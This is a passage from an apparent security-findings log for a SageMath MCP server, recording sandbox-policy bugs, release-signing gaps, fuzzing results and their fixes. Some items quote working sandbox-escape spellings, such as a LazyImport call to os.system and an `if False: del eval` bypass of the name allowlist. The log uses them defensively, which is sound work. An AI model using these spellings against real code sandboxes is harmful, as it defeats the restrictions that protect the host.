reported success, and the next call replayed it -- the exact failure item 84
was fixing, restored by its own error handler.

**Fix.** Collect the failures and raise, naming the paths and saying the state
will be replayed. A caller who asked to discard state is entitled to know it
did not happen.

### The pattern

Item 86 already recorded two patterns from the first review. This is a third,
and it is about how *fixes* fail rather than how features do: **when a security
check cannot complete, the fallback must be refusal.** Three consecutive fixes
chose silence, and in each case the silent path was precisely the vulnerable
one the fix had just removed. `contextlib.suppress` around a security decision
is the smell.

### How to verify

`tests/test_auth.py::test_every_http_transport_gets_the_host_origin_guard`,
`tests/test_sage_worker.py::test_star_export_screen_fails_the_module_when_a_lazy_import_will_not_resolve`,
`tests/test_session.py::test_reset_reports_failure_if_the_journal_cannot_be_deleted`.
Each fails on the code as shipped in 0.8.3's branch. Integration suite 1,311
passed; unit suite at 100% coverage; the regenerated star-export artifact is
identical.

### Status

Fixed 2026-09-20, before 0.8.3 was tagged. The release was held for it.

## 88. The supply-chain claims were unpublishable and uncheckable — low — DONE

### What was wrong

Two defects found while verifying the v0.8.3 release, one in what the release
publishes and one in what the documentation says about it.

**The tag set was short.** `docker/metadata-action` ran with no `tags:` input
in both image jobs, so its defaults produced exactly the git ref and `latest`:
`v0.8.3` and `latest`, plus the `-passagemath` twins. No `0.8.3`, no `0.8`.
The chart's own comment tells operators to "prefer a release tag over `latest`
in anything you deploy", and the tag it steers them towards is the one form
that did exist -- but a deployment could not pin a patch by its bare version,
and nothing could track the `0.8` line to pick up a security patch
automatically. For a project whose last three releases were security releases,
the moving minor tag is the one most worth having.

Worse, the shortfall is invisible from the repository. The tags are decided by
an action's defaults and only observable by pulling; nothing in CI or in the
release output states what was published.

**The signatures were undocumented.** Three README badges claim cosign
signing, SLSA provenance and PEP 740 attestations, and `SECURITY.md`'s threat
model lists "verify signed release images" as a mitigation. Nothing anywhere
said how. The two signing badges linked to `release.yml`, which shows a reader
that signing happens, not how to check it.

That gap is not cosmetic. Keyless Sigstore verification is exactly the case
where a missing recipe becomes a wrong one: `cosign verify` refuses to run
without `--certificate-identity*`, so anyone who wants the check working
invents a pattern, and the pattern that makes the error go away fastest is the
loosest one. `--certificate-identity-regexp='.*'` passes for every identity
Sigstore has ever issued, which is strictly worse than not checking, because it
produces the word "Verification" on stdout.

### The fix

`tags:` is now explicit in both image jobs: the git ref, `{{version}}`,
`{{major}}.{{minor}}`, and `latest` from the existing flavor. No `{{major}}`:
a bare `0` tag on a 0.x project promises a stability the version number denies.

`scripts/check_image_tags.py` runs between the metadata step and the push and
fails the release if any required tag is missing. This cannot be checked before
a release -- `type=semver` produces nothing on a branch, so the dry-run
dispatch the workflow exists for cannot exercise it -- which is precisely why
the assertion belongs inside the release rather than in review.

`SECURITY.md` gains a *Verifying a release* section with the commands for the
image signature, the image provenance and the artifact provenance, and both
signing badges now link to it. Every command in it was run against the
published v0.8.3 before it was written down.

Two things the recipe has to say out loud, because both invert a reader's
conclusion:

- `gh attestation verify` prints nothing and exits 0 when it is not attached to
  a terminal. A reader checking the output rather than the exit status reads
  success as failure, or pipes it and sees silence.
- One attestation covers the wheel, the sdist and the `.mcpb` together, so
  verifying one of the three places all three in the same build.

### What it does not claim

Nothing here says the code is safe. It says the artifact is the one this
repository's tagged workflow built, which is the single supply-chain threat a
local, unauthenticated deployment has no other way to notice.

### How to verify

`tests/test_release_verification.py` applies the documented signer pattern to
the identity a release actually produces, and to four it must reject -- another
repository, another workflow, the release workflow run from a branch, and a
lookalike owner. Loosening the pattern in `SECURITY.md` to `.*sagemath-mcp.*`
fails that test; this was checked by making the change.

The recipe's image references are checked against the tag set
`check_image_tags.expected_tags` requires, so a recipe naming a tag the release
does not publish fails in review rather than in a reader's terminal.

Verified against the live release: both images verify keylessly against
`release.yml@refs/tags/v0.8.3` (three attestations on the primary, two on
`-passagemath`, which carries no image SBOM), and the artifact attestation
names the wheel, sdist and bundle as subjects. A modified copy of the wheel
fails with a 404, there being no attestation for its digest.

### A trap found while backfilling v0.8.3's tags

v0.8.3 predates the `tags:` input, so its bare tags were added by hand. The
obvious tool was wrong. `docker buildx imagetools create -t 0.8.3 <ref>` does
not retag: given a single source it wraps the manifest in a **new index** and
pushes that, under a new digest. So `0.8.3` and `0.8` briefly pointed at
`sha256:0d635d95...`, which nothing had signed, and `cosign verify` on them
failed with "no signatures found" -- a tag that looks official, resolves to a
real image, and cannot be verified.

Redone with `crane tag`, which repoints a tag at an existing digest without
touching the manifest. All eight tags now resolve to the two signed digests
(`f88afd7b` primary, `b2da93112f` passagemath) and all four new tags pass both
`cosign verify` and `gh attestation verify`.

The distinction is worth keeping: `imagetools create` is correct where the
release workflow uses it, assembling a genuinely new multi-arch index that is
then signed at its own digest. It is wrong wherever the digest must be
preserved, and it fails silently -- the push succeeds and prints the new
digest, which reads like success unless you compare it to the source.

The stray index was deleted the same day. Afterwards all eight tags still
resolve to the two signed digests and still verify, which is worth checking
rather than assuming: a cosign signature lives in the registry as its own
`sha256-<digest>.sig` tag, so deleting package versions is not obviously
unrelated to whether signatures survive.

### Status

Fixed 2026-09-20. v0.8.3's bare tags were backfilled the same day and verify;
from the next release the workflow publishes all four itself.

## 89. The module-reach refusal gave advice that could not be followed — low — DONE

### What was wrong

Item 79 closed a sandbox escape by refusing every attribute chain rooted at
`sage`: `sage.misc.lazy_import.LazyImport('os','system')('id')` ran as caller
code, and the deny-by-default allowlist could not see it, because `sage` is an
ordinary allowlisted name and the guard enumerated dangerous *segments* --
a list that will always be one Sage release behind.

Refusing the root was right and stays. What was wrong was the sentence it
refused with, and the claim recorded next to its ceiling:

> It costs about 1,089 examples, and that is a **boundary, not a gap**: every
> one of them has a direct spelling (`exp(1)`, not `sage.functions.log.exp(1)`),
> which is what the message says.

Nobody had measured that. `scripts/analyse_module_reach.py`, written for this
item, did: of the 1,090 corpus examples the rule refuses, **835 reach a leaf
that is offered under no spelling at all**. `sage.rings.ideal.Katsura` is
mathematics; there is no `Katsura` to name. The single instruction the message
gave was, for four out of five callers, the one instruction that could not be
followed -- and the ceiling comment asserted the opposite as settled fact.

Only 84 of the 1,090 were the case the comment described.

### The fix

Two changes, and the first is smaller than it looks.

**The star-export table now authorizes both spellings.** `from
sage.rings.ideal import *` was already permitted, because the module passes
`_star_export_screen` as a whole, and it already binds `Katsura`.
`sage.rings.ideal.Katsura` names the same object by a longer path, so
permitting it grants nothing the star import does not already grant. It is not
a relaxation with a justification; it is a second spelling of something already
allowed. One table, one screen, one drift test -- there is no new artifact and
no second list that could fall out of step with the first.

Everything about the check fails closed:

- The chain must end in a screened NAME. `sage.rings.ideal` alone is the module
  object, and handing a caller one is the pivot items 61/62/63 exist to
  prevent, so it is still refused.
- Anything hanging off the leaf makes a different, unlisted prefix, so
  `sage.rings.ideal.Katsura.attr` is refused on its maximal node.
- A module the screen has not passed is simply absent from the table, so
  `sage.misc.persist.unpickle_global` -- item 79's escape -- is refused by the
  same code path that permits `Katsura`.

**The message is now conditional.** A leaf the server offers gets the original
advice, and now names the spelling (`name the function directly: 'ZZ'`). A leaf
it does not gets told so plainly. A caller who cannot act on a refusal should at
least not be sent looking for something that was never there.

### Thirteen modules, and what the screen could not decide

The modules behind the largest blocks of the 835 were screened and admitted:
`sage.rings.ideal` (89 examples), `sage.structure.element` (36), the three
graph backends (90 together), and nine smaller ones.

Three screened CLEAN and were excluded anyway, which is the part worth
remembering -- the screen reads a module for code execution, not for what the
mathematics is:

- **`sage.env`** exports 75 names, and they are `SAGE_ROOT`, `SAGE_SRC` and the
  rest of the installation's filesystem layout. Nothing in it executes; all of
  it is the filesystem boundary the policy withholds.
- **`sage.symbolic.constants`** re-exports `unpickle_Constant` and
  `register_symbol` next to `pi` and `e`. The constants are already offered by
  name, so admitting it would add the pickle and symbol-table helpers and
  almost no mathematics.
- **`sage.manifolds.utilities`** is real mathematics but re-exports `latex`.
  The reason recorded here -- that the server withholds `latex` by name and
  `SECURITY.md` documents it as withheld -- **was wrong**, and item 92
  corrects it: `latex` is allowlisted and callable, and no line of
  `SECURITY.md` says otherwise. The module stays excluded for the reason item
  92 establishes instead: a star export binds the real `latex` object, which
  trips the caller-bound exemption and re-opens the attribute surface the
  call-only rule closes.

A clean screen is a floor, not the decision. `sage.libs.ecl` has had that
written next to it since item 60; `sage.env` is the sharpest example yet.

### Two bugs found by probing, both over-refusing

Neither reached a test first, and both would have made the change do nothing:

1. The root `Name` node `sage` was refused by its own rule before the chain
   rule ran. Fixed the way `operator.le` was, by exempting that node.
2. `ast.walk` judges every intermediate node, and `sage.rings` is not a listed
   module, so a permitted chain was refused on its own prefix. Fixed by
   exempting the prefixes of a fully-permitted chain **by node identity, not by
   spelling** -- which is what keeps `sage.rings.ideal` written alone refused.

A third came from the coverage gate, and it was the only one that opened
something. A partial branch in `_permitted_chain_nodes` marked the case where a
chain has no `Name` at its root: `things[0].sage.rings.ideal.Katsura`.
`_attribute_segments` omits a root that is not a Name, so that chain reads as
`sage.rings.ideal.Katsura` to the check while `.sage` is an attribute of
whatever the subscript returned -- and it was being permitted. The permit now
requires a real `Name` root, which is what ties the spelling to the module it
claims to name. Nothing but the 100% branch gate pointed at it; the case is
obscure enough that no probe of mine had thought to write it.

### Result

284 corpus examples recovered: 4,366 refusals to 4,082, acceptance 98.8340% to
**98.9098%** against an enforced floor of 98.50%. The module-reach rule falls
from 1,090 to 806, and the ceiling entry that made the false claim is now three
entries counting three different things, so the honest one cannot hide inside
the other again.

The wider finding is that this line of work is nearly finished. Of the 4,082
refusals that remain, 1,927 are external programs and the bulk of the rest are
pickle machinery, introspection and doctest-local variables. The star-export
lever, which carried items 77/78/80, has about 27 examples left in it.

### How to verify

`tests/test_security_bypass.py` --
`test_the_star_export_spelling_does_not_reopen_the_sage_tree` runs sixteen
chains that must stay refused: item 79's escape, the curated exclusions, bare
module objects, prefixes, unexported names under a listed module, and the
aliased root from item 52. `test_a_refusal_does_not_send_the_caller_after_a_name_that_is_not_there`
and its converse pin both halves of the message.

`test_ordinary_sage_attribute_use_still_works` now has
`sage.rings.integer.Integer(5)` accepted and `sage.functions.log.exp(1)`
refused -- the two halves on opposite sides of the line, which states where the
line is more precisely than either alone.

### Status

Fixed 2026-09-20. Corpus sweep green on SageMath 10.9 with the ceilings
rewritten; unit suite at 100% coverage.

## 90. `del` was counted as a binding, and bought the allowlist exemption — medium — DONE

### How it was found

Deliberately, for once. Every previous item in this file was found by review or
by a report; this one came from pointing a generative fuzzer at
`validate_code`, which is what the security suite had never had. 82,074
generated programs that genuinely reference a denied name, in expression and
statement contexts nested to depth three.

Three classes of acceptance came back. Two are the policy working: `Store`
(`attrgetter = 1`) and the binding forms (`def attach(): pass`) are
**shadowing**, which is exactly how deny-by-default is documented to work --
the caller's own value replaces the name, and reading it afterwards reads
their value. The third was real.

### What was wrong

`_bound_names` counted `ast.Del` as binding a name:

```python
if isinstance(node, ast.Name) and isinstance(node.ctx, (ast.Store, ast.Del)):
    bound.add(node.id)
```

Deleting a name is the opposite of creating one. And `_bound_names` walks the
whole tree, reachable or not, so:

```python
if False:
    del eval
eval("1")
```

validated. This is item 37's trap -- `if False: sage = 1` buying the
exemption -- which was closed for the `sage` root specifically and left open
for every other name in the allowlist. Measured over the denied set, the
spelling unlocked **thirteen** names: `eval`, `locals`, `vars`, `input`,
`breakpoint`, `memoryview`, `os`, `sys`, `subprocess`, `builtins`,
`unpickle_global`, `copyreg`, `pickle`.

**None of them executed.** Every one was checked against a real worker, and
all eight payloads died on `NameError`: the namespace scrub removes the Sage
helpers and `_restricted_builtins` removes the builtins, so the second lock
held while the first was open. That is the layering `SECURITY.md` describes,
working as described. It is still a finding, by the standard that file sets:
a name reached by a spelling the rules do not see counts even when no payload
can be built from it.

### The second bug, from the same rule

`del` of a name the server provides was accepted, and the namespace persists
between calls. Verified against a real worker:

```
del Integer   ->  accepted
2 + 2         ->  NameError: name 'Integer' is not defined
```

The Sage preparser rewrites every integer literal to `Integer(...)`, so one
`del` breaks arithmetic for the remainder of the session -- about as confusing
a failure as this server can produce, and the model that caused it would have
no way to connect the two calls. `del x` removes a predefined symbol, breaking
the invariant `symbols.py` exists to hold.

This is not a privilege escalation: a caller can only break its own session.
It is a correctness bug against a documented invariant, and it was free to
trigger.

### The fix

`ast.Del` is no longer a binding. Separately, deleting a name in
`ALLOWED_CALLER_NAMES` or `PREDEFINED_SYMBOLS` is refused: **you may delete
what you brought, not what the server provided.** Assignment is untouched,
because shadowing replaces a name while deleting removes it -- the asymmetry
is the whole point. `del my_var` still works, and the refusal names the
assignment to use instead, including `x = var('x')` for a predefined symbol.

Cost: 23 corpus examples, all doctests tidying up a local they had just
assigned. 98.9098% to 98.9037%, floor 98.50%. Priced with its own ceiling.

### The harness needed the same scrutiny as the code

Two ways this nearly reported nothing, both worth recording because a fuzzer
that cannot fail is worse than no fuzzer:

- The first campaign judged the **source text** rather than the parsed tree,
  and reported `f'{{name}}'` as a bypass. Those are literal braces; no name is
  in the program at all. An hour went into a finding that did not exist.
- The first harness prepended the name-selector byte to the source, so nearly
  every input was a `SyntaxError` and the campaign printed "clean" over
  almost nothing. `fuzz/fuzz_validate.py` now counts what it actually judged
  and fails if that is fewer programs than it has templates.

### How to verify

`tests/test_security_property.py` builds contexts rather than listing them --
the seven hand-written `_POSITIONS` were the same shape as the enumerated path
segments item 79 had to replace. `test_deleting_a_name_does_not_buy_the_right_to_read_it`
pins the bypass, `test_a_predefined_symbol_cannot_be_deleted` and
`test_a_name_the_server_provides_cannot_be_deleted` pin the session bug, and
`test_a_caller_may_delete_what_it_created` is the counter-property: a policy
that refused every `del` would pass the other three.

`tests/test_fuzz_harness.py` runs the target on every unit run and checks both
oracles fire on planted holes, because a fuzz target is the easiest thing in a
repository to let rot.

`.github/workflows/fuzz.yml` runs it continuously: 50,000 programs on a pull
request touching the policy, two million weekly.

ClusterFuzzLite was wired up first and removed the same day, which is worth
recording rather than quietly dropping. Its base image ships Python 3.11, this
package requires >=3.12, and `compile_python_fuzzer` is bound to the image's
own interpreter, so the build failed outright. Running it on 3.11 anyway would
have been worse than not running it: PEP 701 rewrote f-string parsing in 3.12,
so the policy would have faced a different parser for exactly the construct
that produced this campaign's one false positive. Coverage guidance on the
wrong interpreter is not a trade worth making, and neither is lowering the
floor to suit the tooling. Scorecard's Fuzzing check therefore stays at 0,
which is the correct answer to the question it asks.

### Status

Fixed 2026-09-21. Integration suite green against SageMath 10.9; corpus sweep
green with the new ceiling; unit suite at 100% coverage.

## 91. A malformed protocol frame killed the session — low — DONE

### What was wrong

The second pass of the fuzzing work, over the surfaces `fuzz_validate.py`
does not reach. Two of the three were clean; this one was not.

The worker's protocol loop read a line, parsed it as JSON, and went straight
to `message.get("type")`. Any well-formed JSON that is **not an object** made
that an `AttributeError` that nothing caught, so the loop died:

    []        ->  AttributeError: 'list' object has no attribute 'get'
    "str"     ->  AttributeError: 'str' object has no attribute 'get'
    3, null, true  -- the same

`{"type": "execute"}` with no `code` did it through a `KeyError`, because the
loop indexed `message["code"]` directly.

The worker holds the session's **entire namespace**. An uncaught exception
there does not drop one request; it discards every variable the caller has
built and leaves the parent with a closed pipe and no reason attached.

Frames come from `session.py`, so none of this was reachable from a caller.
It was one bug in that file away from a dead session with no diagnosis --
the same argument the namespace scrub gets, and the same one item 90 ended
on: the second lock is worth having while the first one holds.

### The fix

`_read_frame` is now a pure function returning `(frame, error)`, exactly one
of which is set, or both None for a blank line the loop skips. Extracting it
was worth doing for its own sake: the entire malformed-input surface is now
testable and fuzzable without a subprocess, which is why
`fuzz/fuzz_protocol.py` runs in the unit suite.

A blank line still returns neither, deliberately: answering one with an error
frame would desynchronise the parent's request/response pairing, which would
be a worse bug than the one being fixed.

### The two surfaces that were clean

Recorded because "we looked and found nothing" is worth as much as a finding,
and because the next person should not have to re-derive the oracles.

**The codegen gates** (`fuzz/fuzz_codegen.py`), the higher-consequence surface:
generated templates run under `trusted_policy()`, which permits `sage_eval`.
Two of the three gates return a value interpolated **verbatim** into a line of
generated code, so the contract is not only "safe to evaluate" but "cannot
change the shape of the line it lands in". 150,000 fragments, 30,563 accepted
and checked against: no newline in the output, no added statement, no call the
fragment did not itself bring, and idempotence. The aim was the soft spot
`_validated_expression` documents about itself -- a fragment that will not
parse is screened at token level and returned, and a token screen sees names,
not structure. It holds: unbalanced brackets are refused as unparseable and
comments are refused outright.

The oracle is deliberately calibrated rather than strict. `QQ, factor(1)` is
accepted and does add a call to the template's own call -- but the call came
from the fragment and every name in it is screened, so allowing it is correct.
The check is for calls the *interpolation* conjured, not calls the fragment
brought.

**The import rewriter**, which runs before validation and is the one place
where deleting code can make a program more permissive. Thirteen import shapes
were added to the validate campaign -- aliases, relative, dotted-as, star over
listed and unlisted modules -- and across 214,844 programs no denied name
survived. Two property tests cover what a fuzzer cannot phrase: a star expands
to exactly the screened names, and an unlisted star is never expanded.

### How to verify

`tests/test_sage_worker.py` -- `test_a_frame_that_is_not_an_object_is_refused_not_fatal`
over the five shapes, `test_an_execute_frame_without_code_is_refused_not_fatal`
(which also pins that the refusal carries the request id, so it is
attributable), `test_a_blank_line_is_skipped`, and
`test_a_well_formed_frame_still_passes` as the counter-property.

Verified end to end against a real worker: all eight malformed frames are
answered, and the worker survives to evaluate `1+1` afterwards, which is the
part that matters.

`tests/test_fuzz_harness.py::test_the_workflow_runs_the_target_on_the_python_we_ship`
now fails if a target exists that CI never runs, or if a guarded file
(`security.py`, `codegen.py`, `_sage_worker.py`) is missing from the
workflow's path filter. A harness not wired to the code it covers is the same
as no harness and harder to notice.

### Status

Fixed 2026-09-21. Integration suite 1,366 passed against SageMath 10.9; unit
suite 1,209 at 100% coverage.

## 92. `latex` was documented as blocked, offered in fact, and enumerated in policy — medium — DONE

### How it started

As a curation question. Item 89 excluded `sage.manifolds.utilities` -- real
mathematics, 23 corpus examples -- with this reason:

> it re-exports `latex`, which this server withholds by name and `SECURITY.md`
> documents as withheld. Admitting it would contradict the documentation
> quietly, so it waits for a decision about `latex` rather than settling one.

Every clause of that is wrong. `latex` is in the generated allowlist, is
callable, and its bare name reads fine. No line of `SECURITY.md` mentions it.
The reason was written from memory of a claim elsewhere and never checked
against the policy it described -- and it then justified a decision.

### What was actually true

`USAGE.md` listed `latex` among "names that write, fetch or display", and
`ROADMAP.md` said callers get "no `show`/`latex`/`html`". Checked name by
name against the live policy, **ten of the eleven in that list were accurate
and `latex` was the exception**:

    refused: oeis install_doc show view animate html search_src search_doc
             reference Profiler
    offered: latex

So the documentation had been wrong about exactly one name, for long enough
that it was cited as a reason.

### The real finding

`latex` is not a function; it is an object with thirteen public attributes,
and four of them run a LaTeX toolchain. `latex.has_file(name)` ran
`call("kpsewhich %s" % name, shell=True)` as the container user on 10.9.
Those four were refused **by name**. The other nine -- `engine`,
`extra_preamble`, `matrix_delimiters` and the rest -- were accepted.

That is the enumeration shape item 79 had to abandon for the `sage` tree:
a list of dangerous members is only ever as good as the members someone
thought of, and a fourteenth attribute in a future Sage would not be on it.
The nine are inert, but for a reason that belongs to this server rather than
to the object -- nothing here ever compiles LaTeX, so a preamble setting goes
nowhere. That is a property that could change without anyone revisiting this.

### The decision

**`latex` is callable and not reachable into.** The name stays offered, every
attribute of it is refused, and `call_only_names` is the policy field that
says so.

Measured before deciding, which is what settled it:

| | corpus uses |
| --- | ---: |
| `latex(...)` and the bare name | **1,408** |
| `latex.<attr>`, all thirteen | 58 |

Refusing the name outright to match the documentation would have cost 1,408
examples of ordinary mathematics. Deny-by-default on the attributes costs 48
that were not already refused -- 98.9037% to **98.8908%**, against a floor of
98.50%. All 58 are typesetting rather than mathematics.

This **reverses a prior deliberate relaxation**, and that is worth saying
plainly rather than letting it look like a tidy-up.
`test_latex_the_function_and_its_harmless_methods_still_work` asserted that
`latex.extra_preamble()` and `latex.matrix_delimiters(...)` validate. The
1,387 refusals that relaxation was written for were the **calls**, which are
untouched; what changes is the two methods the test also pinned. The test is
amended in place with the reason, not deleted.

### The bug the new rule found in itself

The first implementation exempted any name the caller had *bound*, which is
the shadowing principle the rest of the policy runs on: `latex = 1` gives the
caller their own object and its attributes are theirs.

But a star export binds the **real** object. `sage.schemes.toric.fano_variety`
is on the curated list and re-exports `latex`, so:

    from sage.schemes.toric.fano_variety import *
    latex.engine

returned the genuine bound method from a real session -- the rule bypassed
through a module already on the list, the day it was written. Caught by a
test written for the possibility before it was known to be real.

The exemption is now for names the caller **assigned** -- an assignment, a
def, a parameter -- which is what "the caller owns this value" actually
means. An import binds someone else's object and earns nothing.

### And the module that started it

`sage.manifolds.utilities` stays excluded, for a reason that is now true: it
re-exports `latex`, and admitting it would bind the real object for anyone
who star-imports it. The rule above means that no longer grants attribute
access, but the curated list should not be quietly handing out call-only
names regardless.

### A dead ceiling, revived

`DELIBERATE_RULES` carried `"refused:'X' may be called but not reached into"`
with a comment describing this exact design. Nothing emitted that message --
the rule had never been implemented, so the ceiling counted zero and read as
though it were working. It counts 48 now.

### How to verify

`tests/test_security.py` -- `test_latex_may_be_called`,
`test_latex_may_not_be_reached_into` over all thirteen attributes,
`test_a_caller_may_reach_into_its_own_latex` as the counter-property,
`test_a_star_export_does_not_hand_back_a_call_only_name` (which fails if no
listed module re-exports a call-only name any more, so it cannot pass
vacuously), and `test_the_docs_do_not_claim_latex_is_blocked`.

Verified against a real session: `latex.engine` refused bare and through the
star import, `latex(x^2)` returns `x^{2}`, and a caller's own `latex` keeps
its attributes.

### Status

Fixed 2026-09-21. Corpus sweep green at 98.8908%; integration suite green;
unit suite 1,226 at 100% coverage.

## 93. Two clients could have composed to one storage key — low — DONE

### What was wrong

Storage keys compose as `scope::name`, and the default workspace keys on the
**bare scope** so that journal filenames stayed what they were before named
sessions existed. That shortcut makes the composition non-injective:

    key_for("A",    "x")       -> "A::x"
    key_for("A::x", "default") -> "A::x"

One client's named workspace and another client's default, sharing a worker
and therefore a namespace -- every variable, every definition. The docstring
on `resolve_key` states the guarantee absolutely: "a caller cannot fabricate a
handle to reach another's state, so unguessability is the isolation
guarantee." Unguessability covers the handles. It says nothing about the keys
those handles resolve to.

### Reachability, checked rather than assumed

The scope is the MCP session id. Measured on 2026-09-21 against a real
streamable-HTTP server:

- fastmcp issues the id itself, as a hex UUID with no separator in it.
- A client-supplied `Mcp-Session-Id` is refused with **404**, not honoured.

So this is **not reachable today**, and the finding is a latent one. It is
worth fixing anyway, for the reason items 90 and 91 ended on: the invariant
holding it shut belongs to a dependency and is asserted nowhere in this
repository, while what it guards is the only thing the key scheme exists to
do. A fastmcp release that accepted a client's id, or a future transport that
derives the scope differently, would open it with nothing here objecting.

### The fix

`key_for` refuses a scope containing the separator. Refusing costs nothing --
no id fastmcp issues contains one -- and it leaves every key shape exactly as
it was. Changing the key format instead would have renamed every persisted
journal on disk, which is a real cost for a latent bug.

### The other two surfaces in this pass

**The tool parameter surface.** `test_no_caller_string_is_interpolated_into_
generated_code_unguarded` walks only functions carrying a `@tool` or
`@resource` decorator, so a tool that hands a caller string to a **helper**
which interpolates it is invisible to it -- and generated code runs under
`trusted_policy()`, which re-permits `sage_eval`. Four helpers interpolate a
parameter. All four are safe: three are MCP prompts, which produce text for
the model rather than code, and `_savefig_snippet` is only ever called with
`_SAVE_FORMAT[image_format]`, a lookup in a two-entry dict behind a
`Literal["png", "svg"]` that pydantic enforces -- two locks, neither of them
that test. A companion test now covers helpers with a reviewed-exception
table, and fails on a fifth. Confirmed to fail on a planted one.

**The two gates that had not been fuzzed.** `_validated_identifier` must
return something that is an identifier and stays one statement when
interpolated as a bare name; `_encode_literal` must round-trip and contain no
call. Both clean.

### How to verify

`tests/test_workspace_handles.py` --
`test_a_scope_may_not_contain_the_separator` pins the refusal,
`test_distinct_workspaces_never_share_a_key` is the general property over
generated pairs (two workspaces differing in scope or normalised name never
compose to one key), and `test_an_unminted_handle_is_always_refused` pins that
an unknown handle raises rather than opening a fresh workspace -- which would
be the worse failure, since the caller would believe they had reached one.

`tests/test_generated_code_lint.py::test_no_helper_interpolates_a_parameter_
into_generated_code_unguarded` for the helper surface.

### Status

Fixed 2026-09-21. Integration suite 1,387 passed; unit suite 1,230 at 100%
coverage.

## 94. The verifier raised where it should have refused, and ten settings were undocumented — low — DONE

### The auth surface

`verify_token` is the one function whose entire job is answering yes or no,
and it had an input that made it do neither: a lone surrogate cannot be UTF-8
encoded, so `token.encode("utf-8")` raised `UnicodeEncodeError` out of the
verifier. A 500 where a 401 belongs.

Reachability was measured rather than argued. Against a real
streamable-HTTP server with auth enabled, every byte sequence tried in the
`Authorization` header -- a UTF-8 encoded surrogate, a raw `\xed\xa0`, high
latin-1 bytes -- returned a clean **401**. Header bytes decode as latin-1,
which never produces a surrogate, so this is not reachable over HTTP.

Fixed anyway: `verify_token` takes a `str`, and refusing is the only answer it
should have for one it cannot encode. Third latent finding in a row where the
first lock held on an invariant belonging to something else (items 90, 91, 93).

The rest of the auth path came back clean: the correct token accepts, every
near-miss rejects (prefix, suffix, empty, unicode homoglyph, embedded NUL, a
100,000-character input), and the comparison stays `secrets.compare_digest`.

### Ten undocumented settings, four of them security toggles

This server reads 25 environment variables. Ten appeared in no `.md` file at
all, and four of those turn parts of the security policy off:

- `SAGEMATH_MCP_SECURITY_NAME_ALLOWLIST=false` disables deny-by-default, which
  is the layer items 45/46 were built to install.
- `SAGEMATH_MCP_SECURITY_ALLOW_IMPORTS=true` re-enables imports, which item 27
  established is how caller code gets back everything the scrub removed.
- `SAGEMATH_MCP_SECURITY_ALLOWED_IMPORTS` and `..._IMPORT_PREFIXES` do the
  same for named modules.

`CLAUDE.md` already required security toggles to be documented when they
change. Nothing enforced it, and these were never documented at all -- a
switch an operator could only find by reading source.

Two more matter operationally and were equally invisible:
`SAGEMATH_MCP_PERSIST_SESSIONS` and `SAGEMATH_MCP_PERSIST_DIR` journal caller
code to disk, which is the file item 84's reset bug was about.

### The pointer that pointed nowhere

`USAGE.md` told readers to adjust settings "as documented in `README.md`".
`README.md` mentions no environment variable at all -- zero occurrences. A
reference to documentation that does not exist is worse than silence, because
it stops the reader looking further. Found by grepping the claim rather than
by following it.

`USAGE.md` now carries the full configuration reference, in four tables, with
the security section headed by what those switches give up.

### Figures that had drifted two releases

`README.md`, `ROADMAP.md` and `TESTING.md` quoted corpus acceptance as 98.83%
and 98.92%. The sweep read **98.8908%** and **98.9740%**. The counts were
stale too -- 4,366 refusals against a measured 4,153, and a suite "collecting
1,320 tests" that collects 1,375.

Prose numbers drift because nothing regenerates them, so
`tests/test_docs_corpus_figures.py` now reads `doctest-corpus-stats.md` and
fails when the prose disagrees. It earned its place immediately: the first
run caught a refusal count of 4,105 that I had copied from my own earlier
note rather than from the artifact.

The passagemath figure is checked loosely rather than exactly -- that sweep
runs in its own CI lane against a different runtime and its stats file is a
build artifact, not a commit. An assertion that cannot be made precisely is
better made loosely than dropped.

### How to verify

`tests/test_docs_settings.py` -- every setting the code reads has a row, no
row describes a setting nothing reads, the security toggles are marked as
weakening, and `USAGE.md` does not refer readers to a `README.md` section that
does not exist. `tests/test_docs_corpus_figures.py` for the numbers.
`tests/test_auth.py` for the verifier.

### Status

Fixed 2026-09-21.

## 95. The metrics redaction was a denylist — low — DONE

### What was wrong

Item 58 stopped the monitoring resource handing one client another client's
error message, rejected code and untruncated stdout. The fix pops three named
fields:

```python
_CLIENT_TEXT_FIELDS = ("last_error", "last_security_violation", "last_error_details")

data = snapshot()
for field in _CLIENT_TEXT_FIELDS:
    data.pop(field, None)
return data
```

Publish-everything-except. That is the enumeration shape items 79 and 92 had
to abandon: the three names are the free-text fields *someone thought of*, and
a field added to `EvaluationMetrics.snapshot()` afterwards publishes itself.

Measured before changing anything -- a planted `last_rejected_code` came
straight through `public_snapshot`.

### The lock that actually held

It did not reach the wire. `MonitoringSnapshot` is a pydantic model, pydantic
ignores unknown keys by default, and the extra field was dropped at model
construction.

So the resource was safe, and safe for a reason nobody wrote down. The
docstring claimed otherwise, in as many words:

> Everything a caller could mine for another client's inputs or outputs is
> dropped **here** rather than at the resource, so the redaction travels with
> the data.

The redaction did not travel with the data. A pydantic default did the work,
and a default is not a decision -- `model_config = {"extra": "allow"}` on that
model, added for an unrelated reason, would have published the field with
nothing objecting.

### The fix

`public_snapshot` now copies out `_PUBLIC_FIELDS` and nothing else. A field
added to the metrics later is private until someone lists it, which makes the
docstring's claim true and leaves the pydantic model as the backstop it reads
like rather than the only lock.

`_CLIENT_TEXT_FIELDS` no longer drives the redaction and would be dead weight,
except that it records *which* fields carry per-client text and why that
matters. A test keeps it load-bearing by asserting the two sets never
intersect.

### The two surfaces that came back clean

**The session resource.** `{scope}` is the one caller-controlled part of the
URI, and the manager's map holds every client's workspaces. 4,000 generated
scopes -- including `all`, `*`, `../other`, another client's full key
`theirs::secret`, control characters and percent-encoding -- produced no
cross-client disclosure and no exception. The filter is on `ctx.session_id`,
which the caller does not choose; `{scope}` only selects a workspace name
inside it. Item 57's fix holds.

**The counters.** 16 threads x 3,000 operations, 38,283 recorded: no lost
updates, `attempts == successes + failures` at the end, and the invariants
held at every snapshot taken from inside the race. Both checks are now tests,
at a size that keeps them fast.

### How to verify

`tests/test_monitoring.py` --
`test_public_snapshot_withholds_a_field_nobody_listed` plants the field and
asserts what the docstring claims,
`test_no_known_free_text_field_is_public` keeps the item-58 knowledge
load-bearing, `test_the_public_fields_are_exactly_the_model_fields` ties the
allowlist to the wire contract in both directions, and
`test_the_counters_survive_concurrent_writers` is the race.

`tests/test_workspace_handles.py::test_the_session_resource_never_returns_another_clients_workspace`
for the resource.

### Status

Fixed 2026-09-21. Unit suite 1,274 at 100% coverage.

## 96. Every Dependabot PR was red for the same structural reason — low — DONE

### What was wrong

`requirements-passagemath.txt` is a **generated export** of `uv.lock`, which
